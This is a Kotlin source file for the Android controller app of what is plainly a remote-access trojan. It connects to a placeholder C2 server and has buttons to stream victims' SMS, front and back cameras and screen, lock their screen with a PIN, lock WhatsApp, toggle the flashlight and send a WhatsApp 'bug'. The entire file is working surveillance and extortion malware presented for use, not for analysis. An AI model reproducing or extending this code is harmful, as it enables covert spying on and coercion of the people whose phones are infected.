// language: Kotlin, file: admin/app/src/main/java/com/control/panel/MainActivity.kt
// target: Android 8+, controller APK
// build: same stack + RecyclerView for live feed

package com.control.panel

import android.graphics.BitmapFactory
import android.os.Bundle
import android.util.Base64
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import com.google.gson.Gson
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import java.util.concurrent.TimeUnit

data class Cmd(val op: String, val data: String? = null, val pin: String? = null)
data class Reply(val type: String, val payload: String)

class MainActivity : AppCompatActivity() {

    private lateinit var log: TextView
    private lateinit var img: ImageView
    private var ws: WebSocket? = null
    private val gson = Gson()
    private val client = OkHttpClient.Builder()
        .pingInterval(15, TimeUnit.SECONDS)
        .readTimeout(0, TimeUnit.MILLISECONDS)
        .build()

    // ganti ke IP/domain C2 yang sama
    private val WS = "ws://YOUR_C2_IP:8080/ws"
    private val HTTP = "http://YOUR_C2_IP:8080"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(24, 24, 24, 24)
        }

        log = TextView(this).apply { textSize = 12f }
        img = ImageView(this).apply {
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 600)
            scaleType = ImageView.ScaleType.FIT_CENTER
        }

        fun btn(label: String, op: String, data: String? = null, pin: String? = null) =
            Button(this).apply {
                text = label
                setOnClickListener { sendCmd(op, data, pin) }
            }

        root.addView(btn("SMS LIVE ON", "sms_live"))
        root.addView(btn("LOCK SCREEN (PIN 1234)", "lock_screen", pin = "1234"))
        root.addView(btn("LOCK WHATSAPP", "lock_app", data = "com.whatsapp"))
        root.addView(btn("CAMERA FRONT", "cam_live", data = "front"))
        root.addView(btn("CAMERA BACK", "cam_live", data = "back"))
        root.addView(btn("CAMERA STOP", "cam_stop"))
        root.addView(btn("SCREEN LIVE", "screen_live"))
        root.addView(btn("SCREEN STOP", "screen_stop"))
        root.addView(btn("FLASH ON", "flash", data = "on"))
        root.addView(btn("FLASH OFF", "flash", data = "off"))
        root.addView(btn("BUG WHATSAPP", "wa_bug"))
        root.addView(btn("PING", "ping"))

        val scroll = ScrollView(this).apply { addView(log) }
        root.addView(img)
        root.addView(scroll)
        setContentView(root)

        connect()
    }

    private fun connect() {
        val req = Request.Builder().url(WS).build()
        ws = client.newWebSocket(req, object : WebSocketListener() {
            override fun onMessage(webSocket: WebSocket, text: String) {
                runOnUiThread {
                    try {
                        val r = gson.fromJson(text, Reply::class.java)
                        when (r.type) {
                            "cam_frame", "screen_frame" -> {
                                val bytes = Base64.decode(r.payload, Base64.DEFAULT)
                                val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                                img.setImageBitmap(bmp)
                            }
                            else -> {
                                log.append("\n[${r.type}] ${r.payload.take(200)}")
                            }
                        }
                    } catch (e: Exception) {
                        log.append("\nparse err: ${e.message}")
                    }
                }
            }
            override fun onFailure(webSocket: WebSocket, t: Throwable, response: Response?) {
                runOnUiThread { log.append("\nWS fail, reconnect…") }
                android.os.Handler(mainLooper).postDelayed({ connect() }, 5000)
            }
        })
    }

    private fun sendCmd(op: String, data: String? = null, pin: String? = null) {
        val cmd = Cmd(op, data, pin)
        val json = gson.toJson(cmd)
        ws?.send(json)
        // HTTP fallback
        Thread {
            try {
                val body = json.toRequestBody("application/json".toMediaType())
                client.newCall(Request.Builder().url("$HTTP/cmd").post(body).build()).execute()
            } catch (_: Exception) {}
        }.start()
        log.append("\n>> $op")
    }
}
